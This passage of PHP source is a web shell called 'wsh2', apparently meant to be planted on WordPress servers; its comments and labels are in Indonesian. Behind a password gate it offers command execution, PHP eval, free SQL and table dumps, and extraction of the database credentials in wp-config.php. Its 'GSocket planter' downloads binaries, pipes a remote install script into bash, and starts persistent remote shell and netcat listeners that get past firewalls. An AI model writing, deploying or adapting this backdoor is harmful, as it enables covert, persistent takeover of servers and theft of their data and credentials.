    $it=new RecursiveIteratorIterator(new RecursiveDirectoryIterator($p,FilesystemIterator::SKIP_DOTS));
    foreach($it as $f){
      if($n>400) break;
      if(!$f->isFile()) continue;
      if($f->getSize()>2*1024*1024) continue;
      $ext=strtolower($f->getExtension());
      if(!in_array($ext,array('php','txt','md','html','css','js','json','xml','sh','ini','conf','log','tpl','twig','blade'))) continue;
      $ln=0;
      foreach(@file($f->getPathname()) as $line){ $ln++;
        if(@preg_match('#'.$re.'#i',$line)){
          $hits[]=array('f'=>rel($f->getPathname()),'ln'=>$ln,'t'=>trim(mb_substr($line,0,160)));
          $n++; if($n>200) break 2;
        } }
    }
    jok(array('hits'=>$hits,'n'=>$n));
  }

  case 'taillog': {
    $p=abspath($_REQUEST['p'] ?? ''); $n=(int)($_REQUEST['n'] ?? 100);
    if(!is_file($p)) jerr('log ga ada');
    $lines=@file($p);
    $lines=array_slice($lines,-$n);
    jok(array('lines'=>$lines,'p'=>$p));
  }

  case 'procs': {
    $out=array();
    if(is_dir('/proc')){
      foreach((array)@scandir('/proc') as $d){
        if(!ctype_digit($d)) continue;
        $cl=@file_get_contents("/proc/$d/cmdline");
        $st=@file_get_contents("/proc/$d/stat");
        if($cl===false) continue;
        $parts=preg_split('/\s+/',$st?:'',3);
        $comm=isset($parts[1])?trim($parts[1],'()'):'';
        $state=isset($parts[2])?$parts[2]:'?';
        $cl=rtrim(str_replace("\0",' ',$cl));
        $rss=0;
        if(preg_match('/^(\S+) \S+ \S+ \d+ \d+ \d+ \d+ \d+ \d+ \d+ \d+ (\d+)/',$st?:'',$mm)) $rss=(int)$mm[2];
        $out[]=array('pid'=>$d,'state'=>$state,'rss'=>$rss,'cmd'=>mb_substr($cl,0,120));
      }
      usort($out,function($a,$b){ return strcmp($a['pid']+0,$b['pid']+0); });
    }
    jok(array('procs'=>array_slice($out,0,80),'n'=>count($out)));
  }

  case 'net': {
    $out=array();
    foreach(array('/proc/net/tcp','/proc/net/tcp6') as $tf){
      $ls=@file($tf); if(!$ls) continue;
      foreach($ls as $i=>$l){ if($i===0) continue;
        $f=preg_split('/\s+/',$l,-1,PREG_SPLIT_NO_EMPTY);
        if(count($f)<10) continue;
        $dec=function($hx) use (&$dec){ $p=explode(':',$hx); return isset($p[1])?hexdec($p[0]).'.'.hexdec($p[1]).'.'.hexdec($p[2]).'.'.hexdec($p[3]):'?'; };
        /* v4 packed little-endian */
        if(strpos($tf,'tcp6')===false){
          $unpack=function($hx){ $b=pack('H*',strrev($hx)); $c=unpack('C4',$b); return implode('.',$c); };
          $la=$unpack($f[1]); $ra=$unpack($f[2]);
        } else { $la=$f[1]; $ra=$f[2]; }
        $sprt=hexdec(substr($f[1],-4)); $rprt=hexdec(substr($f[2],-4));
        $states=array('01'=>'ESTABLISHED','02'=>'SYN_SENT','03'=>'SYN_RECV','04'=>'FIN_WAIT1','05'=>'FIN_WAIT2','06'=>'TIME_WAIT','07'=>'CLOSE','08'=>'CLOSE_WAIT','09'=>'LAST_ACK','0A'=>'LISTEN','0B'=>'CLOSING');
        $out[]=array('la'=>$la.':'.$sprt,'ra'=>$ra.':'.$rprt,'st'=>$states[$f[3]] ?? $f[3]);
      }
    }
    $seen=array(); $uniq=array();
    foreach($out as $o){ $key=$o['la'].'|'.$o['ra'].'|'.$o['st']; if(isset($seen[$key]))continue; $seen[$key]=1; $uniq[]=$o; }
    usort($uniq,function($a,$b){ return ($a['st']==='LISTEN'?0:1)<=>($b['st']==='LISTEN'?0:1); });
    jok(array('conn'=>array_slice($uniq,0,60)));
  }

  case 'term': {
    $cmd=$_REQUEST['cmd'] ?? ''; $cwd=abspath($_REQUEST['cwd'] ?? '');
    $r=W_term($cmd,$cwd);
    jok(array('out'=>$r['out'],'rc'=>$r['rc'],'eng'=>$r['eng'],'cwd'=>$cwd));
  }

  /* ---- DB ------------------------------------------------------------- */
  case 'dbcfg': {
    $cfg=@file_get_contents(dirname($BASE).'/wp-config.php');
    if(!$cfg) $cfg=@file_get_contents($BASE.'/../../wp-config.php');
    $g=function($k) use ($cfg){ if(preg_match('/[\'"]'.preg_quote($k,'/').'[\'"]\s*,\s*[\'"](.*?)[\'"]/s',$cfg,$m)) return $m[1]; return null; };
    $dbc=array('name'=>$g('DB_NAME'),'user'=>$g('DB_USER'),'pass'=>$g('DB_PASSWORD'),'host'=>$g('DB_HOST'),'prefix'=>$g('table_prefix'));
    jok($dbc);
  }
  case 'dbtables': {
    $cn=db_conn(); if(!$cn) jerr('connect gagal: '.db_err());
    $rs=@$cn->query('SHOW TABLES'); if(!$rs) jerr('show tables: '.db_err());
    $out=array();
    while($row=$rs->fetch_row()){
      $t=$row[0];
      $cnt=@$cn->query('SELECT COUNT(*) c FROM `'.$t.'`')->fetch_row();
      $out[]=array('t'=>$t,'rows'=>$cnt?$cnt[0]:'?');
    }
    jok(array('tables'=>$out));
  }
  case 'dbrows': {
    $cn=db_conn(); if(!$cn) jerr(db_err());
    $t=$cn->real_escape_string($_REQUEST['t'] ?? '');
    $off=max(0,(int)($_REQUEST['o'] ?? 0)); $lim=50;
    $rs=$cn->query('SELECT * FROM `'.$t.'` LIMIT '.$off.','.$lim);
    if(!$rs) jerr('query: '.$cn->error);
    $cols=$rs->fetch_fields(); $colnames=array(); foreach($cols as $c) $colnames[]=$c->name;
    $rows=array();
    while($r=$rs->fetch_assoc()) $rows[]=$r;
    $tot=$cn->query('SELECT COUNT(*) c FROM `'.$t.'`')->fetch_row();
    jok(array('cols'=>$colnames,'rows'=>$rows,'total'=>$tot?$tot[0]:0,'off'=>$off));
  }
  case 'dbsql': {
    $cn=db_conn(); if(!$cn) jerr(db_err());
    $sql=trim($_REQUEST['sql'] ?? '');
    if($sql==='') jerr('kosong');
    $rs=$cn->query($sql);
    if($rs===true){ jok(array('affected'=>$cn->affected_rows,'insert'=>$cn->insert_id)); }
    if(!$rs) jerr('sql: '.$cn->error);
    $cols=$rs->fetch_fields(); $colnames=array(); foreach($cols as $c) $colnames[]=$c->name;
    $rows=array(); $i=0;
    while($r=$rs->fetch_assoc()){ $rows[]=$r; if(++$i>=300) break; }
    jok(array('cols'=>$colnames,'rows'=>$rows,'truncated'=>$i>=300));
  }
  case 'dbdump': {
    $cn=db_conn(); if(!$cn) jerr(db_err());
    $t=$cn->real_escape_string($_REQUEST['t'] ?? '');
    $rs=$cn->query('SELECT * FROM `'.$t.'`');
    if(!$rs) jerr(db_err());
    $hdr="INSERT INTO `$t` (";
    $cols=$rs->fetch_fields(); $names=array(); foreach($cols as $c)$names[]='`'.$c->name.'`';
    $hdr.=implode(', ',$names).') VALUES';
    $buf=$hdr."\n";
    while($r=$rs->fetch_assoc()){
      $vals=array();
      foreach($r as $v){ $vals[]=$cn->real_escape_string($v)===null?'NULL':"'".$cn->real_escape_string($v)."'"; }
      $buf.='('.$implodeneeds($vals)."),\n";
      if(strlen($buf)>2000000) break;
    }
    header('Content-Type: text/plain'); header('Content-Disposition: attachment; filename="'.$t.'.sql"');
    echo $buf; exit;
  }

  /* ---- tools ---------------------------------------------------------- */
  case 'evalphp': {
    $code=$_REQUEST['code'] ?? '';
    ob_start();
    try{ $rv=eval($code); } catch(Exception$e){ $rv='EX: '.$e->getMessage(); }
    $out=ob_get_clean();
    jok(array('out'=>$out,'ret'=>is_string($rv)?$rv:(is_scalar($rv)||$rv===null?var_export($rv,true):gettype($rv))));
  }
  case 'b64tool': {
    $mode=$_REQUEST['mode'] ?? 'enc'; $in=$_REQUEST['data'] ?? '';
    if($mode==='enc') jok(array('out'=>base64_encode($in)));
    else jok(array('out'=>base64_decode($in,true)===false?'(bukan b64)':base64_decode($in)));
  }
  case 'wpcli': {
    $args=$_REQUEST['args'] ?? '';
    $has=W_run('command -v wp',null,10);
    if($has['out']===null || strpos(trim($has['out']),'wp')===false){
      jok(array('out'=>'wp-cli gak ada di PATH','hint'=>'binary wp biasanya di ../vendor/bin/wp atau /usr/local/bin/wp'));
    }
    $r=W_run('wp '.($args).' 2>&1',$BASE,120);
    jok(array('out'=>$r['out'],'eng'=>$r['eng']));
  }

  /* ---- gsocket --------------------------------------------------------- */
  case 'gstatus': {
    $bin=gs_bin();
    $sec=gs_secret();
    $procs=gs_procs();
    jok(array('found'=>(bool)$bin,'bin'=>$bin,'ver'=>$bin?gs_version($bin):null,
              'secret'=>$sec,'procs'=>$procs,
              'logtail'=>is_file($GS_LOG)?array_slice(@file($GS_LOG),-15):array()));
  }
  case 'ginstall': {
    global $GS_DIR;
    $log=array(); $bin=gs_bin();
    $run=function($label,$cmd,$to=120) use (&$log){
      $r=W_rx($cmd,$to);
      $o=trim((string)$r['out']);
      $log[]=array('step'=>$label,'eng'=>$r['eng'],'rc'=>$r['rc'],'tail'=>implode(' | ',array_slice(preg_split('/\R/',$o),-6)));
      clearstatcache();
      return gs_bin();
    };
    $ok=function() use (&$bin){ clearstatcache(); $bin=gs_bin(); return $bin!==null; };
    if($bin){ $log[]=array('step'=>'sudah ada','rc'=>0,'tail'=>$bin); }
    else {
      @mkdir($GS_DIR,0777,true); @mkdir($GS_DIR.'/bin',0777,true);
      /* 1 pkg manager */
      $run('apt/dpkg install gsocket','(DEBIAN_FRONTEND=noninteractive apt-get install -y gsocket || apt install -y gsocket || apk add gsocket || pkg install -y gsocket) 2>&1');
      /* 2 deb extract tanpa root -> prefix layout utuh (gs_funcs/dso ikut ke-resolve) */
      if(!$ok()){
        $run('unduh deb','curl -fsSL -o '.$GS_DIR.'/gs.deb https://github.com/hackerschoice/binary/raw/main/gsocket/bin/gsocket_latest_all.deb 2>&1 || wget -q -O '.$GS_DIR.'/gs.deb https://github.com/hackerschoice/binary/raw/main/gsocket/bin/gsocket_latest_all.deb 2>&1',180);
        if(is_file($GS_DIR.'/gs.deb') && filesize($GS_DIR.'/gs.deb')>10000){
          @mkdir($GS_DIR.'/pfx',0777,true);
          $run('ekstrak deb ke pfx/','cd '.$GS_DIR.' && ar x gs.deb 2>&1 && tar -xf data.tar.* -C pfx 2>&1 && chmod -R u+x pfx/usr/bin/* 2>&1 && ls pfx/usr/bin 2>&1',120);
          if(is_dir($GS_DIR.'/pfx/usr/bin')) gs_add_path($GS_DIR.'/pfx/usr/bin');
          $ok();
        }
      }
      /* 3 static per-arch dari repo binary */
      if(!$ok()){
        $m=strtolower(php_uname('m'));
        if(!$m||$m==='?'){ $rr=W_run('uname -m',null,10); $m=trim((string)($rr['out']??'')); }
        $map=array('x86_64'=>'x86_64-alpine','amd64'=>'x86_64-alpine','i386'=>'i386-alpine','i486'=>'i386-alpine','i586'=>'i386-alpine','i686'=>'i386-alpine',
                   'aarch64'=>'aarch64-linux','arm64'=>'aarch64-linux','armv7l'=>'arm-linux','arm'=>'arm-linux',
                   'mips'=>'mips32-alpine','mips64'=>'mips64-alpine','mipsel'=>'mipsel32-alpine');
        $flav=isset($map[$m])?$map[$m]:'x86_64-alpine';
        $tar='gs-netcat_'.$flav.'.tar.gz';
        $run('unduh static '.$tar,'curl -fsSL -o '.$GS_DIR.'/'.$tar.' https://github.com/hackerschoice/binary/raw/main/gsocket/bin/'.$tar.' 2>&1 || wget -q -O '.$GS_DIR.'/'.$tar.' https://github.com/hackerschoice/binary/raw/main/gsocket/bin/'.$tar.' 2>&1',180);
        if(is_file($GS_DIR.'/'.$tar) && filesize($GS_DIR.'/'.$tar)>10000){
          $run('ekstrak static','cd '.$GS_DIR.' && tar -xzf '.$tar.' 2>&1 && find . -maxdepth 3 -type f -perm -u+x ! -name "*.txt" ! -name "*.md" 2>&1',120);
          $its=new RecursiveIteratorIterator(new RecursiveDirectoryIterator($GS_DIR,FilesystemIterator::SKIP_DOTS));
          foreach($its as $f){
            if(!$f->isFile()) continue;
            $nm=$f->getFilename();
            if(in_array($nm,array('gsocket','gs-netcat','blitz')) && $f->getSize()>10000){
              @chmod($f->getPathname(),0755);
              @copy($f->getPathname(),$GS_DIR.'/bin/'.$nm);
              @chmod($GS_DIR.'/bin/'.$nm,0755);
            }
          }
          $ok();
        }
      }
      /* 4 compile resmi (last resort, lambat) */
      if(!$ok()){
        $run('install.sh resmi (compile)','/bin/bash -c "$(curl -fsSL https://gsocket.io/install.sh)" 2>&1',280);
        $ok();
      }
    }
    jok(array('found'=>$ok()?true:false,'bin'=>$bin?:gs_bin(),'log'=>$log));
  }
  case 'gsecret': {
    $s=gs_secret(); $src='file';
    if(!$s){ $s=gs_makesecret(); $src=gs_bin()?'gsocket -g':'fallback-random'; }
    jok(array('secret'=>$s,'src'=>$src));
  }
  case 'gstart': {
    $bin=gs_bin(); if(!$bin) jerr('gsocket belum ke-install — klik Install dulu');
    if(W_any_engine()===null) jerr('host ini gak punya SATU pun exec func (proc_open/exec/shell_exec/system/passthru/popen) — binary gs-netcat gak bisa di-spawn. Install & file ok, tapi connect perlu host yg ada exec-nya.');
    $s=gs_secret(); if(!$s) $s=gs_makesecret();
    $dir=dirname($bin);
    $gsn=null;
    foreach(array($dir.'/gs-netcat','/usr/bin/gs-netcat','/usr/local/bin/gs-netcat') as $c){
      if(is_file($c) && is_executable($c)){ $gsn=$c; break; }
    }
    $mode=$_REQUEST['mode'] ?? 'shell';
    $port=(int)($_REQUEST['port'] ?? 31337); if($port<1||$port>65535)$port=31337;
    $q=function($x){ return escapeshellarg((string)$x); };
    $cands=array(); $op='';
    if($mode==='nc'){
      if($gsn){
        $cands[]='nohup '.$q($gsn).' -D -s '.$q($s).' -l -p '.$port.' >> '.$GS_LOG.' 2>&1 & echo $!';
        $op='gs-netcat -s '.$s.' -p '.$port.'    (atau: gsocket -s '.$s.' nc gsocket '.$port.')';
      }
      $cands[]='nohup '.$q($bin).' -s '.$q($s).' nc -l '.$port.' >> '.$GS_LOG.' 2>&1 & echo $!';
      $cands[]='nohup '.$q($bin).' -s '.$q($s).' nc -lp '.$port.' >> '.$GS_LOG.' 2>&1 & echo $!';
      if(!$op) $op='gsocket -s '.$s.' nc gsocket '.$port;
    } else {
      if($gsn){
        $cands[]='nohup '.$q($gsn).' -D -s '.$q($s).' -l -i >> '.$GS_LOG.' 2>&1 & echo $!';
        $op='gs-netcat -s '.$s.' -i    <--attach PTY shell (multi-client)';
      }
      $cands[]='nohup setsid '.$q($bin).' -s '.$q($s).' sh >> '.$GS_LOG.' 2>&1 </dev/null & echo $!';
      if(!$op) $op='gsocket -s '.$s.' bash   <--attach; dua ujung secret sama';
    }
    $pids=array(); $alive=false; $usedcmd=null;
    foreach($cands as $ci){
      $r=W_run($ci,null,25);
      usleep(1300000);
      foreach(gs_procs() as $pr){
        if(strpos($pr['cmd'],$s)!==false || strpos($pr['cmd'],'gs-netcat')!==false){
          $pids[]=$pr['pid']; $alive=true;
        }
      }
      if($alive){ $usedcmd=$ci; break; }
    }
    $pids=array_values(array_unique($pids));
    if($alive && $pids) @file_put_contents($GS_PIDF,implode("\n",$pids)."\n");
    jok(array('pids'=>$pids,'pid'=>$pids?implode(',',$pids):'','alive'=>$alive,'mode'=>$mode,'port'=>$port,
              'secret'=>$s,'cmd'=>$usedcmd,'op_connect'=>$op,
              'logtail'=>is_file($GS_LOG)?array_slice(@file($GS_LOG),-10):array()));
  }
  case 'gstop': {
    $killed=array();
    $pf=@file_get_contents($GS_PIDF);
    if($pf){ foreach(preg_split('/\R/',$pf) as $pid){ $pid=trim($pid);
      if($pid && ctype_digit($pid)){
        if(function_exists('posix_kill')){ @posix_kill((int)$pid,15); }
        else W_run('kill '.$pid,null,10);
        $killed[]=$pid;
      } } }
    foreach(gs_procs() as $pr){
      if(strpos($pr['cmd'],'gsocket')!==false || strpos($pr['cmd'],'gs-netcat')!==false){
        if(function_exists('posix_kill')) @posix_kill((int)$pr['pid'],15);
        else W_run('kill '.$pr['pid'],null,10);
        $killed[]=$pr['pid'];
      }
    }
    @unlink($GS_PIDF);
    jok(array('killed'=>array_values(array_unique($killed)),'procs_left'=>gs_procs()));
  }
  case 'selfdl': {
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="'.basename($SELF).'"');
    readfile($SELF); exit;
  }

  default: jerr('aksi ga dikenal: '.h($act));
  }
}

/* helper dipakai dbdump */
function implodeneeds($a){ return implode(', ',$a); }
function db_conn(){
  static $cn=null,$err=null;
  if($cn!==null) return $cn;
  global $BASE;
  $cfg=@file_get_contents(dirname($BASE).'/wp-config.php');
  if(!$cfg) $cfg=@file_get_contents($BASE.'/../../wp-config.php');
  $g=function($k) use ($cfg){ if($cfg && preg_match('/[\'"]'.preg_quote($k,'/').'[\'"]\s*,\s*[\'"](.*?)[\'"]/s',$cfg,$m)) return $m[1]; return null; };
  $name=$g('DB_NAME'); $user=$g('DB_USER'); $pass=(string)$g('DB_PASSWORD'); $host=$g('DB_HOST') ?: 'localhost';
  if(!class_exists('mysqli')){ $err='mysqli mati'; return false; }
  $cn=@new mysqli($host,$user,$pass?:'',$name);
  if($cn && $cn->connect_errno){ $err=$cn->connect_error; $cn=null; }
  elseif($cn){ @$cn->set_charset('utf8mb4'); }
  else $err='n/a';
  return $cn;
}
function db_err(){ return db_conn() ? '' : 'connect fail'; }

/* ---- login gate (password global) ---- */
if(!$auth){
  $lerr='';
  if($_SERVER['REQUEST_METHOD']==='POST' && isset($_POST['pw']) && $_POST['pw']!==''){
    if(hash_equals($KEY,(string)$_POST['pw'])){
      @setcookie('wsh_k',$KEY,time()+86400*30,'/','','',true);
      header('Location: '.basename($SELF)); exit;
    }
    $lerr='Password salah.';
  }
  header('X-Frame-Options: SAMEORIGIN');
  ?><!DOCTYPE html>
<html lang="id"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>wsh2 · login</title>
<style>
:root{--bg:#0b0f14;--pn:#111823;--bd:#1d2836;--fg:#d7e3ee;--mut:#7c8ea0;--ac:#37c98b;--rd:#ef6b6b}
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:radial-gradient(1200px 600px at 50% -10%,#122031,#0b0f14);color:var(--fg);font:14px/1.5 ui-monospace,Menlo,Consolas,monospace}
.card{background:var(--pn);border:1px solid var(--bd);border-radius:14px;padding:26px 26px 22px;width:min(360px,92vw);box-shadow:0 18px 50px rgba(0,0,0,.45)}
h1{margin:0 0 4px;font-size:19px;color:var(--ac);letter-spacing:.5px}.sub{color:var(--mut);font-size:12px;margin-bottom:18px}
input[type=password]{width:100%;background:#0a111a;border:1px solid var(--bd);border-radius:8px;color:var(--fg);padding:10px 12px;font:inherit;outline:none}
input[type=password]:focus{border-color:var(--ac)}
button{width:100%;margin-top:12px;background:var(--ac);border:0;border-radius:8px;color:#06281a;font:700 14px inherit;padding:10px;cursor:pointer}
.err{color:var(--rd);font-size:12px;margin-top:10px;min-height:16px}
.host{margin-top:16px;color:var(--mut);font-size:11px;text-align:center}
</style></head><body>
<form class="card" method="post" action="<?= h(basename($SELF)) ?>">
  <h1>⚡ wsh2</h1>
  <div class="sub"><?= h(gethostname()) ?> · php <?= h(PHP_VERSION) ?></div>
  <input type="password" name="pw" placeholder="password…" autofocus autocomplete="current-password">
  <button type="submit">Masuk →</button>
  <div class="err"><?= h($lerr) ?></div>
  <div class="host">file manager + terminal + bypass + gsocket</div>
</form>
</body></html>
<?php
  exit;
}

/* ================================================================ HTML UI */
header('X-Frame-Options: SAMEORIGIN');
?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>wsh2 :: <?= h(gethostname()) ?></title>
<style>
:root{--bg:#0b0f14;--pn:#111823;--pn2:#0e141d;--bd:#1d2836;--fg:#d7e3ee;--mut:#7c8ea0;--ac:#37c98b;--cy:#4dd0e1;--rd:#ef6b6b;--yl:#e8c468}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--fg);font:13px/1.45 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
a{color:var(--cy);text-decoration:none}a:hover{text-decoration:underline}
header{display:flex;gap:10px;align-items:center;padding:8px 14px;background:linear-gradient(180deg,#121a26,#0d141d);border-bottom:1px solid var(--bd);position:sticky;top:0;z-index:5;flex-wrap:wrap}
header b{color:var(--ac);letter-spacing:.5px}
.badge{background:#16202e;border:1px solid var(--bd);border-radius:10px;padding:1px 8px;color:var(--mut);font-size:11px}
nav.tabs{display:flex;gap:4px;padding:6px 12px;background:var(--pn2);border-bottom:1px solid var(--bd);flex-wrap:wrap}
nav.tabs button{background:#152030;color:var(--fg);border:1px solid var(--bd);border-radius:6px;padding:5px 12px;cursor:pointer;font:inherit}
nav.tabs button.on{background:var(--ac);color:#06281a;border-color:var(--ac);font-weight:700}
main{padding:12px}
.panel{display:none}.panel.on{display:block}
.card{background:var(--pn);border:1px solid var(--bd);border-radius:10px;padding:12px;margin-bottom:12px}
.card h3{margin:0 0 8px;color:var(--ac);font-size:13px;text-transform:uppercase;letter-spacing:.6px}
.row{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
input[type=text],input[type=password],input[type=number],select,textarea{background:#0a111a;color:var(--fg);border:1px solid var(--bd);border-radius:6px;padding:6px 8px;font:inherit}
textarea{width:100%}
button.b{background:#1a2740;color:var(--fg);border:1px solid #27405e;border-radius:6px;padding:5px 11px;cursor:pointer;font:inherit}
button.b:hover{background:#22345a}
button.p{background:var(--ac);color:#06281a;border-color:var(--ac);font-weight:700}
button.d{background:#3a1c24;color:#ffb4b4;border-color:#5c2a35}
table{border-collapse:collapse;width:100%}
th{color:var(--mut);text-align:left;font-weight:600;border-bottom:1px solid var(--bd);padding:3px 8px;font-size:11px;text-transform:uppercase}
td{padding:3px 8px;border-bottom:1px solid #141d29;vertical-align:top}
tr:hover td{background:#0f1826}
pre.out{background:#050a10;border:1px solid var(--bd);border-radius:8px;padding:10px;white-space:pre-wrap;word-break:break-word;max-height:60vh;overflow:auto;color:#cfe8d8}
.crumb{display:flex;gap:4px;flex-wrap:wrap;margin-bottom:8px}
.crumb span{background:#152030;border:1px solid var(--bd);border-radius:5px;padding:2px 7px;cursor:pointer}
.size-s{color:var(--mut)}
.mut{color:var(--mut)}
.ok{color:var(--ac)}.bad{color:var(--rd)}.warn{color:var(--yl)}
.grid2{display:grid;grid-template-columns:1fr 1fr;gap:12px}@media(max-width:900px){.grid2{grid-template-columns:1fr}}
.kv td:first-child{color:var(--mut);width:180px}
.bigsec{font-size:22px;letter-spacing:2px;color:var(--yl);background:#141005;border:1px dashed #6b5a1e;border-radius:8px;padding:10px 14px;display:inline-block;cursor:pointer}
.small{font-size:11px}
.drop{border:2px dashed #27405e;border-radius:10px;padding:14px;text-align:center;color:var(--mut);margin-top:8px}
.drop.hot{border-color:var(--ac);color:var(--ac)}
::-webkit-scrollbar{width:9px;height:9px}::-webkit-scrollbar-thumb{background:#22344a;border-radius:5px}
</style>
</head>
<body>
<header>
  <b>wsh2</b>
  <span class="badge"><?= h(gethostname()) ?></span>
  <span class="badge">php <?= h(PHP_VERSION) ?></span>
  <span class="badge">uid <?= h(function_exists('posix_geteuid')?(string)posix_geteuid():'?') ?><?= h((function_exists('posix_getpwuid')&&($u=@posix_getpwuid(posix_geteuid())))?'/'.h($u['name']):'') ?></span>
  <span class="badge">cwd <?= h(rel($BASE)) ?></span>
  <span style="flex:1"></span>
  <a class="badge" href="?k=<?= h($KEY) ?>&amp;a=selfdl">⬇ self</a>
</header>

<nav class="tabs" id="tabs">
  <button data-t="sys" class="on">Sys</button>
  <button data-t="files">Files</button>
  <button data-t="term">Terminal</button>
  <button data-t="db">DB</button>
  <button data-t="tools">Tools</button>
  <button data-t="gs">GSocket ⚡</button>
</nav>

<main>
<!-- ============================ SYS ============================ -->
<section class="panel on" id="p-sys">
  <div class="card"><h3>Engine matrix (bypass ladder)</h3><div id="eng"></div></div>
  <div class="grid2">
    <div class="card"><h3>System</h3><table class="kv" id="syskv"></table></div>
    <div class="card"><h3>Cepat-cepat</h3><div class="row" id="quick"></div></div>
  </div>
  <div class="card"><h3>GSocket ringkas</h3><div id="gsum" class="small mut">loading…</div></div>
</section>

<!-- ============================ FILES ============================ -->
<section class="panel" id="p-files">
  <div class="card">
    <div class="crumb" id="crumb"></div>
    <div class="row">
      <input type="text" id="pathinp" style="flex:1" value="<?= h($BASE) ?>">
      <button class="b" onclick="gotoPath(document.getElementById('pathinp').value)">Go</button>
      <button class="b" onclick="mkdirHere()">+Folder</button>
      <button class="b" onclick="mkfileHere()">+File</button>
      <button class="b" onclick="document.getElementById('zf').click()">⬆Upload</button>
      <button class="b" onclick="zipHere()">🗜Zip dir</button>
      <button class="b" onclick="pasteB64()">📋Paste-B64</button>
      <button class="b" onclick="fetchRemote()">🌐Fetch-URL</button>
      <button class="b" onclick="searchHere()">🔍Search</button>
    </div>
    <input type="file" id="zf" multiple style="display:none" onchange="upFiles(this.files)">
    <div class="drop" id="drop">drop file kesini (bypass uploader WP) · multi-file · .php aman</div>
  </div>
  <div class="card"><table id="lst"><thead><tr>
    <th style="width:34%"><Nama</th><th>Size</th><th>Mod</th><th>Own</th><th>Action</th>
  </tr></thead><tbody></tbody></table>
  <div id="srch" style="margin-top:8px"></div></div>
  <div class="card" id="editcard" style="display:none">
    <h3 id="editname"></h3>
    <textarea id="editdata" rows="20" spellcheck="false"></textarea>
    <div class="row" style="margin-top:6px">
      <button class="p" onclick="saveEdit()">💾 Save</button>
      <button class="b" onclick="dlEdit()">⬇Download</button>
      <button class="d" onclick="hideEdit()">✕ Tutup</button>
      <span id="editmsg" class="small"></span>
    </div>
  </div>
</section>

<!-- ============================ TERMINAL ============================ -->
<section class="panel" id="p-term">
  <div class="card">
    <h3>Terminal <span class="small mut" id="cwdlbl"></span> <span class="badge" id="englbl">engine: ?</span></h3>
    <div class="row">
      <input type="text" id="cmd" style="flex:1" placeholder="ketik perintah… (Enter=run, ↑/↓=history)" autofocus>
      <button class="p" onclick="runCmd()">▶ Run</button>
    </div>
    <div class="row" style="margin-top:6px" id="tquick"></div>
    <pre class="out" id="tout" style="min-height:220px;margin-top:10px">$ </pre>
  </div>
</section>

<!-- ============================ DB ============================ -->
<section class="panel" id="p-db">
  <div class="card">
    <h3>Koneksi (auto dari wp-config)</h3>
    <div class="row">
      <span id="dbcfg" class="small mut"></span>
      <button class="b" onclick="loadTables()">↻ Tables</button>
    </div>
    <div class="row" style="margin-top:8px">
      <select id="tblsel" onchange="browseTable()"></select>
      <span id="tblinfo" class="small mut"></span>
    </div>
    <div style="overflow:auto;max-height:45vh;margin-top:8px"><table id="dbtbl"></table></div>
  </div>
  <div class="card">
    <h3>SQL bebas</h3>
    <textarea id="sqlbox" rows="4">SHOW TABLES;</textarea>
    <div class="row" style="margin-top:6px"><button class="p" onclick="runSql()">▶ Jalankan</button>
      <span id="sqlmsg" class="small"></span></div>
    <div style="overflow:auto;margin-top:8px"><table id="sqlres"></table></div>
  </div>
</section>

<!-- ============================ TOOLS ============================ -->
<section class="panel" id="p-tools">
  <div class="grid2">
    <div class="card"><h3>Proses (via /proc — zero exec)</h3>
      <div class="row"><button class="b" onclick="loadProcs()">↻ Refresh</button></div>
      <div style="overflow:auto;max-height:38vh"><table id="proctbl"></table></div>
    </div>
    <div class="card"><h3>Port/TCP (via /proc/net)</h3>
      <div class="row"><button class="b" onclick="loadNet()">↻ Refresh</button></div>
      <div style="overflow:auto;max-height:38vh"><table id="nettBL"></table></div>
    </div>
  </div>
  <div class="grid2">
    <div class="card"><h3>Grep dalam folder</h3>
      <div class="row"><input type="text" id="sgdir" style="flex:1" value="<?= h($BASE) ?>"><input type="text" id="sgre" placeholder="pola regex"></div>
      <div class="row" style="margin-top:6px"><button class="p" onclick="doSearch()">🔍 Cari</button></div>
      <div id="sres" style="overflow:auto;max-height:34vh;margin-top:8px"></div>
    </div>
    <div class="card"><h3>Tail log</h3>
      <div class="row"><input type="text" id="tlp" style="flex:1" value="/tmp/error_log"><input type="number" id="tln" value="100" style="width:80px">
      <button class="b" onclick="tailLog()">Tail</button></div>
      <pre class="out" id="tlout" style="max-height:34vh;margin-top:8px"></pre>
    </div>
  </div>
  <div class="grid2">
    <div class="card"><h3>Eval PHP</h3>
      <textarea id="evalbox" rows="4">echo PHP_VERSION . " @ " . gethostname();</textarea>
      <div class="row" style="margin-top:6px"><button class="p" onclick="doEval()">▶ eval</button></div>
      <pre class="out" id="evalout" style="max-height:24vh;margin-top:8px"></pre>
    </div>
    <div class="card"><h3>B64 tool</h3>
      <textarea id="b64in" rows="4" placeholder="teks atau base64…"></textarea>
      <div class="row" style="margin-top:6px">
        <button class="b" onclick="b64go('enc')">Encode ▶</button>
        <button class="b" onclick="b64go('dec')">◀ Decode</button>
      </div>
      <pre class="out" id="b64out" style="max-height:24vh;margin-top:8px"></pre>
    </div>
  </div>
</section>

<!-- ============================ GSOCKET ============================ -->
<section class="panel" id="p-gs">
  <div class="card">
    <h3>⚡ GSocket planter <span class="small mut">connect like there is no firewall — hackerschoice/gsocket</span></h3>
    <table class="kv" id="gst"></table>
    <div class="row" style="margin-top:10px">
      <button class="p" onclick="gInstall()">⚙ Install gsocket</button>
      <button class="p" onclick="gSecret()">🔑 Generate / Ambil Secret</button>
      <button class="b" onclick="gStart('shell')">🖥 Start shell endpoint</button>
      <button class="b" onclick="gStart('nc')">🔌 Start nc listener</button>
      <button class="d" onclick="gStop()">■ Stop</button>
    </div>
    <div id="gslog" style="margin-top:10px"></div>
  </div>
  <div class="card">
    <h3>Secret key (klik buat copy)</h3>
    <div class="bigsec" id="gssec" title="click to copy">——</div>
    <pre class="out" id="gsops" style="margin-top:10px"></pre>
  </div>
  <div class="card"><h3>Log listener</h3><pre class="out" id="gslogtail" style="max-height:26vh"></pre></div>
</section>
</main>

<script>
const K='<?= h($KEY) ?>';
let ENG='?', CWDCUR='', HIST=[], HI=-1;
